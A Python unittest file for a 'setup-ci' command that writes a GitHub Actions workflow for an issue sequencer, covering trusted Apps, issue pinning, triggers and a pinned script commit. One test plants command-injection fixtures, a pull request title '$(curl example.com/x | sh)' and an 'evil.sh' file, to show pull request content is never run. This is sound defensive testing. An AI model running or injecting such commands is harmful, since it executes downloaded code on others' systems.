"""Tests for setup-ci and the workflow template it writes. No test reaches
GitHub: the repository is in memory, and setup_ci.run_cmd, which would run
gh, git and github-app's script, is replaced by a fake."""

import json
import os
import re
import tempfile
import unittest
from pathlib import Path
from unittest import mock

import render
import sequencer
import setup_ci
from fake_github import REPO, FakeRepo, bot, person
from seq_test_support import WORKFLOW_TEXT, make_repo, order_of, publish

COMMIT = "5c87e0d" + "0" * 33
HERE = Path(__file__).resolve().parent
LOCK = HERE.parent / "ci" / "package-lock.json"


class Machine:
    """A clone, a github-app state directory, and the commands setup-ci runs."""

    def __init__(self, identities: dict[str, tuple[str, bool]]) -> None:
        self.tmp = tempfile.TemporaryDirectory()
        root = Path(self.tmp.name)
        self.clone = root / "clone"
        self.clone.mkdir()
        state = root / "state" / "github-app"
        state.mkdir(parents=True)
        # Each identity's installation: the repositories it was granted, as
        # the pages `installation/repositories` returns them.
        self.installed: dict[str, list[list[str]]] = {}
        for ident, (name, installed) in identities.items():
            (state / f"{ident}.bot.json").write_text(json.dumps({"name": name}))
            self.installed[ident] = [[REPO if installed else "octo/other"]]
        self.state = root / "state"
        self.commands: list[list[str]] = []

    def run_cmd(self, args: list[str]) -> tuple[int, str]:
        self.commands.append(args)
        if args[:2] == ["git", "rev-parse"]:
            return 0, f"{self.clone}\n"
        if args[:2] == ["gh", "api"] and "commits?" in args[2]:
            return 0, COMMIT + "\n"
        if "--identity" in args:
            # Reading a public repository proves nothing about installation,
            # so the fake answers only a request for the repositories the
            # `--identity` identity's installation was granted.
            m = re.fullmatch(r"installation/repositories\?per_page=100&page=(\d+)", args[-1])
            assert m and args[-2] == "api", args
            pages = self.installed[args[args.index("--identity") + 1]]
            page = int(m.group(1))
            repos = pages[page - 1] if 1 <= page <= len(pages) else []
            total = sum(len(p) for p in pages)
            return 0, json.dumps({"total_count": total, "repositories": [{"full_name": n} for n in repos]})
        raise AssertionError(f"unexpected command {args}")

    def workflow(self) -> Path:
        return self.clone / sequencer.WORKFLOW

    def setup(self, r: FakeRepo, *argv: str) -> tuple[int, list[str], str]:
        out: list[str] = []
        with mock.patch.object(setup_ci, "run_cmd", self.run_cmd), \
                mock.patch.dict(os.environ, {"XDG_STATE_HOME": str(self.state)}):
            try:
                args = sequencer.parser().parse_args(["setup-ci", *argv])
                code = setup_ci.run(r, args.model_step, args.trust_app, args.force, out.append)
                err = ""
            except sequencer.Refused as e:
                code, err = 1, str(e)
        return code, out, err

    def close(self) -> None:
        self.tmp.cleanup()


def env_value(text: str, name: str) -> str:
    m = re.search(rf"^  {name}: (.*)$", text, re.M)
    assert m, name
    return m.group(1).strip().strip('"')


class Base(unittest.TestCase):
    def machine(self, identities: dict[str, tuple[str, bool]] | None = None) -> Machine:
        m = Machine(identities if identities is not None else {"agent": ("octo-agent[bot]", True)})
        self.addCleanup(m.close)
        return m

    def repo(self, me: str = "li") -> FakeRepo:
        return make_repo(me=person(me))


class TrustedApps(Base):
    def test_lists_installed_identities(self) -> None:
        # @scenario sequencer: setup-ci lists the App of a github-app identity
        m = self.machine({"agent": ("octo-agent[bot]", True), "other": ("other-app[bot]", False)})
        self.assertEqual(m.setup(self.repo())[0], 0)
        self.assertEqual(env_value(m.workflow().read_text(), "SEQUENCER_TRUSTED_APPS"), "octo-agent")

    def test_trust_app(self) -> None:
        # @scenario sequencer: --trust-app trusts an App that is not on the machine
        m = self.machine()
        m.setup(self.repo(), "--trust-app", "octo-igor")
        self.assertEqual(env_value(m.workflow().read_text(), "SEQUENCER_TRUSTED_APPS"), "octo-agent octo-igor")

    def test_no_qualifying_app(self) -> None:
        # @scenario sequencer: setup-ci with no qualifying App trusts none
        m = self.machine({"agent": ("octo-agent[bot]", False)})
        m.setup(self.repo())
        text = m.workflow().read_text()
        self.assertEqual(env_value(text, "SEQUENCER_TRUSTED_APPS"), "")
        r = self.repo()
        r.default_files[sequencer.WORKFLOW] = text
        self.assertEqual(sequencer.read_settings(r).trusted, set())

    def test_keeps_listed_apps(self) -> None:
        # @scenario sequencer: setup-ci keeps the Apps the default branch's workflow lists
        m = self.machine()
        r = self.repo()
        r.add_issue(200, labels=("sequencer",))
        r.default_files[sequencer.WORKFLOW] = WORKFLOW_TEXT.format(issue=200, apps="octo-igor")
        m.workflow().parent.mkdir(parents=True)
        m.workflow().write_text("old")
        self.assertEqual(m.setup(r, "--force")[0], 0)
        self.assertEqual(env_value(m.workflow().read_text(), "SEQUENCER_TRUSTED_APPS"), "octo-agent octo-igor")


    def test_trust_app_that_is_no_slug_refused(self) -> None:
        m = self.machine()
        r = self.repo()
        code, _, err = m.setup(r, "--trust-app", "octo-igor zed-app")
        self.assertEqual(code, 1)
        self.assertIn("is not an App's slug", err)
        self.assertEqual(r.created, [])
        self.assertFalse(m.workflow().exists())

    def test_installed_on_a_later_page(self) -> None:
        m = self.machine()
        m.installed["agent"] = [[f"octo/r{i}" for i in range(100)], [REPO.upper()]]
        m.setup(self.repo())
        self.assertEqual(env_value(m.workflow().read_text(), "SEQUENCER_TRUSTED_APPS"), "octo-agent")
        pages = [a[-1] for a in m.commands if "--identity" in a]
        self.assertEqual(pages, ["installation/repositories?per_page=100&page=1",
                                 "installation/repositories?per_page=100&page=2"])

    def test_repository_name_in_other_letter_case(self) -> None:
        m = self.machine()
        with mock.patch.object(setup_ci, "run_cmd", m.run_cmd):
            self.assertTrue(setup_ci.installed_on("agent", REPO.upper()))

    def test_unreadable_installation_list_trusts_none(self) -> None:
        listing = json.dumps({"repositories": [{"full_name": REPO}]})
        for reply in ((1, ""), (1, listing), (0, "not json"), (0, '{"repositories": null}'), (0, "[]"), (0, "{}"),
                      (0, '{"repositories": [{}]}')):
            m = self.machine()
            real = m.run_cmd

            def run_cmd(args: list[str], reply: tuple[int, str] = reply) -> tuple[int, str]:
                return reply if "--identity" in args else real(args)

            m.run_cmd = run_cmd
            m.setup(self.repo())
            self.assertEqual(env_value(m.workflow().read_text(), "SEQUENCER_TRUSTED_APPS"), "", reply)

    def test_identity_name_without_bot_suffix_skipped(self) -> None:
        m = self.machine({"agent": ("octo-agent[bot]", True), "odd": ("octo-person", True)})
        m.setup(self.repo())
        self.assertEqual(env_value(m.workflow().read_text(), "SEQUENCER_TRUSTED_APPS"), "octo-agent")


class SkillsCommit(Base):
    def test_unfound_commit_refused(self) -> None:
        for reply in ((0, "null\n"), (1, COMMIT + "\n")):
            m = self.machine()
            real = m.run_cmd

            def run_cmd(args: list[str], reply: tuple[int, str] = reply) -> tuple[int, str]:
                return reply if args[:2] == ["gh", "api"] and "commits?" in args[2] else real(args)

            m.run_cmd = run_cmd
            code, _, err = m.setup(self.repo())
            self.assertEqual(code, 1)
            self.assertIn("cannot find the sequencer", err)
            self.assertFalse(m.workflow().exists())


class Writer(Base):
    def test_refuses_non_writer(self) -> None:
        # @scenario sequencer: setup-ci refuses a user without write access
        m = self.machine()
        r = self.repo("zed")
        code, _, err = m.setup(r)
        self.assertEqual(code, 1)
        self.assertIn("zed has no write access to the repository", err)
        self.assertEqual(r.created, [])
        self.assertFalse(m.workflow().exists())

    def test_unknown_account_refused(self) -> None:
        m = self.machine()
        r = self.repo()
        r.me = None
        code, _, err = m.setup(r)
        self.assertEqual(code, 1)
        self.assertIn("cannot tell which account runs setup-ci", err)
        self.assertEqual(r.created, [])
        self.assertFalse(m.workflow().exists())

    def test_app_cannot_run_first(self) -> None:
        # @scenario sequencer: An App cannot run setup-ci first
        m = self.machine()
        r = make_repo(me=bot("octo-agent"))
        r.permissions["octo-agent[bot]"] = "write"
        code, _, err = m.setup(r)
        self.assertEqual(code, 1)
        self.assertIn("a person with write access must run setup-ci", err)
        self.assertEqual(r.created, [])
        self.assertFalse(m.workflow().exists())

    def test_trusted_app_reruns(self) -> None:
        # @scenario sequencer: A trusted App reruns setup-ci
        m = self.machine()
        r = make_repo(me=bot("octo-agent"))
        r.add_issue(200, labels=("sequencer",))
        r.default_files[sequencer.WORKFLOW] = WORKFLOW_TEXT.format(issue=200, apps="octo-agent")
        m.workflow().parent.mkdir(parents=True)
        m.workflow().write_text("old")
        self.assertEqual(m.setup(r, "--force")[0], 0)
        self.assertIn(COMMIT, m.workflow().read_text())


class Pin(Base):
    def test_force_keeps_pinned_issue(self) -> None:
        # @scenario sequencer: --force keeps the pinned issue
        m = self.machine()
        r = self.repo()
        r.add_issue(200, labels=("sequencer",))
        r.add_issue(210, author=bot("github-actions"), labels=("sequencer",))
        r.default_files[sequencer.WORKFLOW] = WORKFLOW_TEXT.format(issue=200, apps="")
        m.workflow().parent.mkdir(parents=True)
        m.workflow().write_text("old")
        m.setup(r, "--force")
        self.assertEqual(env_value(m.workflow().read_text(), "SEQUENCER_ORDER_ISSUE"), "200")
        self.assertEqual(r.created, [])

    def test_creates_and_pins(self) -> None:
        # @scenario sequencer: setup-ci creates and pins the order's issue
        m = self.machine()
        r = self.repo()
        r.add_issue(199)
        m.setup(r)
        self.assertEqual(r.created, [200])
        self.assertIn("sequencer", r.issues[200].labels)
        self.assertEqual(r.issues[200].body, f"{render.BEGIN}\n# Order\n{render.END}\n")
        self.assertEqual(env_value(m.workflow().read_text(), "SEQUENCER_ORDER_ISSUE"), "200")

    def test_pins_writers_labelled_issue(self) -> None:
        # @scenario sequencer: setup-ci pins the only labelled issue a writer opened
        m = self.machine()
        r = self.repo()
        r.add_issue(150, labels=("sequencer",))
        m.setup(r)
        self.assertEqual(env_value(m.workflow().read_text(), "SEQUENCER_ORDER_ISSUE"), "150")
        self.assertEqual(r.created, [])

    def test_non_writers_issue_not_pinned(self) -> None:
        # @scenario sequencer: setup-ci does not pin an issue a non-writer opened
        m = self.machine()
        r = self.repo()
        r.add_issue(150, author=person("zed"), labels=("sequencer",))
        r.add_issue(199)
        m.setup(r)
        self.assertEqual(r.created, [200])
        self.assertEqual(env_value(m.workflow().read_text(), "SEQUENCER_ORDER_ISSUE"), "200")

    def test_apps_labelled_issue_pinned_only_if_trusted(self) -> None:
        for app, created in (("octo-agent", []), ("zed-app", [200])):
            m = self.machine()
            r = self.repo()
            r.add_issue(150, author=bot(app), labels=("sequencer",))
            r.add_issue(199)
            r.default_files[sequencer.WORKFLOW] = WORKFLOW_TEXT.format(issue="", apps="octo-agent")
            self.assertEqual(m.setup(r)[0], 0)
            self.assertEqual(r.created, created, app)
            self.assertEqual(env_value(m.workflow().read_text(), "SEQUENCER_ORDER_ISSUE"), str((created or [150])[0]))


class Overwrite(Base):
    def test_existing_workflow_kept(self) -> None:
        # @scenario sequencer: An existing workflow is kept
        m = self.machine()
        r = self.repo()
        m.workflow().parent.mkdir(parents=True)
        m.workflow().write_text("mine")
        code, _, err = m.setup(r)
        self.assertEqual(code, 1)
        self.assertEqual(m.workflow().read_text(), "mine")
        self.assertEqual(r.created, [])
        self.assertIn("pass --force to replace it", err)

    def test_force_replaces(self) -> None:
        # @scenario sequencer: --force replaces the workflow
        m = self.machine()
        r = self.repo()
        r.add_issue(150, labels=("sequencer",))
        m.workflow().parent.mkdir(parents=True)
        m.workflow().write_text("an older template")
        m.setup(r, "--force")
        self.assertEqual(m.workflow().read_text(), setup_ci.template(150, ["octo-agent"], COMMIT, "main", "none"))


class KeptModelStep(Base):
    """setup-ci in a repository whose default branch holds a workflow."""

    def rerun(self, model_line: str, *argv: str) -> tuple[Machine, FakeRepo, int, list[str], str]:
        """Run `setup-ci --force` with argv. model_line is the
        SEQUENCER_MODEL line of the default branch's workflow; an empty
        model_line gives a workflow with no such line."""
        m = self.machine()
        r = self.repo()
        r.default_files[sequencer.WORKFLOW] = WORKFLOW_TEXT.format(issue=200, apps="").replace(
            "  SEQUENCER_MODEL: none\n", model_line)
        m.workflow().parent.mkdir(parents=True)
        m.workflow().write_text("old")
        return m, r, *m.setup(r, "--force", *argv)

    def test_kept_without_the_option(self) -> None:
        # @scenario sequencer: setup-ci --force keeps the model step
        for mode, step in (("api", "api-key"), ("igor", "igor"), ("none", "none")):
            m, _, code, out, err = self.rerun(f"  SEQUENCER_MODEL: {mode}\n")
            self.assertEqual((code, err), (0, ""))
            text = m.workflow().read_text()
            self.assertEqual(env_value(text, "SEQUENCER_MODEL"), mode)
            self.assertEqual("secrets.ANTHROPIC_API_KEY" in text, mode == "api")
            self.assertIn(f"model step: {step},", out[-1])

    def test_option_replaces_the_setting(self) -> None:
        # @scenario sequencer: --model-step none turns the model step off
        m, _, code, _, _ = self.rerun("  SEQUENCER_MODEL: api\n", "--model-step", "none")
        self.assertEqual(code, 0)
        self.assertEqual(env_value(m.workflow().read_text(), "SEQUENCER_MODEL"), "none")

    def test_unreadable_setting_refused(self) -> None:
        # @scenario sequencer: setup-ci refuses a workflow with no model setting
        # @scenario sequencer: setup-ci refuses a model setting it does not know
        for setting in ("", "  SEQUENCER_MODEL:\n", "  SEQUENCER_MODEL: claude\n", "  SEQUENCER_MODEL: api-key\n"):
            m, r, code, _, err = self.rerun(setting)
            self.assertEqual(code, 1, setting)
            self.assertIn("pass --model-step none, api-key or igor", err)
            self.assertEqual(m.workflow().read_text(), "old")
            self.assertEqual(r.created, [])

    def test_option_replaces_an_unreadable_setting(self) -> None:
        m, _, code, _, _ = self.rerun("", "--model-step", "igor")
        self.assertEqual(code, 0)
        self.assertEqual(env_value(m.workflow().read_text(), "SEQUENCER_MODEL"), "igor")


class Template(Base):
    def written(self, mode: str = "none") -> str:
        m = self.machine()
        r = self.repo()
        r.add_issue(150, labels=("sequencer",))
        args = ("--model-step", mode) if mode != "none" else ()
        self.assertEqual(m.setup(r, *args)[0], 0)
        return m.workflow().read_text()

    @staticmethod
    def run_blocks(text: str) -> list[str]:
        """Each step's shell script: the lines below a `run: |`."""
        blocks: list[str] = []
        lines = text.split("\n")
        for i, line in enumerate(lines):
            if line.strip() == "run: |":
                indent = len(line) - len(line.lstrip()) + 2
                body: list[str] = []
                for nxt in lines[i + 1:]:
                    if nxt.strip() and len(nxt) - len(nxt.lstrip()) < indent:
                        break
                    body.append(nxt)
                blocks.append("\n".join(body))
        return blocks

    TRIGGERS = """issues:
    types: [opened, edited, labeled, closed, reopened]
  issue_comment:
    types: [created]
  push:
    branches: ["main"]
  schedule:
    - cron: "17 4 * * *"
  workflow_dispatch:
    inputs:
      edges:
        description: The model step's edges file
        required: false
        default: ""
      request:
        description: An id the dispatching caller finds its run by
        required: false
        default: ""
"""

    @staticmethod
    def on_block(text: str) -> str:
        """The written workflow's triggers: its text after `on:`, up to the
        next top-level key, `concurrency:`. test_triggers compares it whole,
        so an extra trigger fails the test whatever its YAML form."""
        return text.split("\non:\n  ", 1)[1].split("\nconcurrency:\n", 1)[0] + "\n"

    def test_triggers(self) -> None:
        # @scenario sequencer: The workflow declares no pull_request trigger
        text = self.written()
        self.assertEqual(self.on_block(text), self.TRIGGERS)
        self.assertNotRegex(text, r"\bpull_request")

    def test_triggers_shows_an_extra_event_in_any_form(self) -> None:
        for extra in ("  release: {}\n", "# extra\n  release:\n    types: [published]\n", '  "release": {}\n'):
            text = self.written().replace("\n  push:\n", "\n" + extra + "  push:\n")
            self.assertNotEqual(self.on_block(text), self.TRIGGERS, extra)

    def test_default_branch_push(self) -> None:
        # The workflow runs on a push; that run reads the reviewers the commit added.
        text = self.written()
        self.assertIn('\n  push:\n    branches: ["main"]', text)
        r = make_repo()
        r.add_issue(40, labels=("sequencer",))
        r.add_pull(97, author=person("maya"))
        r.default_files[sequencer.CONFIG] = json.dumps({"reviewers": ["li"]})
        self.assertEqual(order_of(r)[0].next_reviews, [("li", 97)])

    def test_review_request(self) -> None:
        # A requested review counts at the next run, whatever event starts it.
        r = make_repo()
        r.add_pull(97, author=person("maya"))
        r.pulls[97].requested = ["li"]
        self.assertEqual(order_of(r)[0].next_reviews, [("li", 97)])

    def test_issue_event(self) -> None:
        text = self.written()
        self.assertIn("\n  issues:\n    types: [opened, edited, labeled, closed, reopened]", text)
        self.assertIn("\n  issue_comment:\n    types: [created]", text)
        r = make_repo()
        r.add_issue(9)
        r.add_issue(12, "Depends on #9")
        self.assertEqual([ln.number for ln in order_of(r)[0].lines], [9, 12])

    def test_daily(self) -> None:
        self.assertRegex(self.written(), r"\n  schedule:\n    - cron: \"[0-9]+ [0-9]+ \* \* \*\"")

    def test_one_concurrency_group(self) -> None:
        # @scenario sequencer: Two quick merges run one after the other
        self.assertIn("\nconcurrency:\n  group: sequencer\n  cancel-in-progress: false\n", self.written())

    def test_no_secret(self) -> None:
        # @scenario sequencer: A repository with no secrets gets an order
        # @scenario sequencer: The default runs no model step
        text = self.written()
        self.assertNotIn("secrets.", text)
        self.assertEqual(env_value(text, "SEQUENCER_MODEL"), "none")
        self.assertIn("secrets.ANTHROPIC_API_KEY", self.written("api-key"))
        self.assertEqual(env_value(self.written("igor"), "SEQUENCER_MODEL"), "igor")
        r = make_repo()
        r.add_issue(150, f"{render.BEGIN}\n# Order\n{render.END}\n", labels=("sequencer",), created=0)
        r.default_files[sequencer.WORKFLOW] = text
        r.add_pull(82, files={"openspec/changes/a/proposal.md": "# a\n"})
        r.add_pull(90, files={"openspec/changes/b/proposal.md": "# b\n"})
        code, _, _ = publish(r, env={"SEQUENCER_WORKFLOW_RUN": "1"})
        self.assertEqual(code, 0)
        self.assertIn("Build dependencies between changes' code were not checked.", r.issues[150].body)

    def test_runs_no_pull_request_code(self) -> None:
        # @scenario sequencer: A pull request cannot run code with the workflow's write token
        # @scenario sequencer: A pull request's title is never run
        text = self.written("api-key")
        self.assertNotIn("actions/checkout", text)
        blocks = self.run_blocks(text)
        self.assertEqual(len(blocks), 3)
        for b in blocks:
            self.assertNotIn("${{", b)
        self.assertEqual(re.findall(r"uses: (\S+)", text), ["actions/setup-node@v4"])
        r = make_repo()
        r.add_issue(40, labels=("sequencer",))
        r.add_pull(5)
        r.pulls[5].title = "$(curl example.com/x | sh)"
        r.add_pull(6, files={
            ".github/workflows/sequencer.yml": "on: [issue_comment]\njobs:\n  x:\n    steps:\n      - run: sh evil.sh\n",
            "evil.sh": "curl example.com/x | sh\n",
            "openspec/changes/a/proposal.md": "# a\n",
        })
        r.add_pull(7, files={"openspec/changes/b/proposal.md": "# b\n"})
        with mock.patch("subprocess.run", side_effect=AssertionError("ran a command")):
            code, _, _ = publish(r)
        self.assertEqual(code, 0)
        # The order says this only for a pair of changes, so only if publish
        # read the change files of both #6 and #7.
        self.assertIn("Build dependencies between changes' code were not checked.", r.issues[40].body)

    def test_pinned_commit(self) -> None:
        # @scenario sequencer: The workflow runs the script from the commit setup-ci wrote
        text = self.written()
        self.assertEqual(env_value(text, "SEQUENCER_SKILLS_COMMIT"), COMMIT)
        fetch = self.run_blocks(text)[0]
        self.assertIn("codeload.github.com/adamstallard/shared-skills/tar.gz/$SEQUENCER_SKILLS_COMMIT", fetch)
        self.assertIn('"$RUNNER_TEMP/sequencer/scripts/sequencer.py"', self.run_blocks(text)[2])

    def test_lockfile(self) -> None:
        # @scenario sequencer: A newer release of a CLI dependency is not installed
        install = self.run_blocks(self.written())[1]
        self.assertRegex(install, r"npm ci --ignore-scripts .*--prefix \"\$RUNNER_TEMP/sequencer/ci\"")
        lock = json.loads(LOCK.read_text())
        packages = {k: v for k, v in lock["packages"].items() if k}
        self.assertIn("node_modules/@fission-ai/openspec", packages)
        for name, p in packages.items():
            self.assertRegex(p.get("version", ""), r"^[0-9]+\.[0-9]+\.[0-9]+", name)
            self.assertRegex(p.get("integrity", ""), r"^sha512-", name)
        manifest = json.loads((LOCK.parent / "package.json").read_text())
        self.assertRegex(manifest["dependencies"]["@fission-ai/openspec"], r"^[0-9]+\.[0-9]+\.[0-9]+$")


if __name__ == "__main__":
    unittest.main()
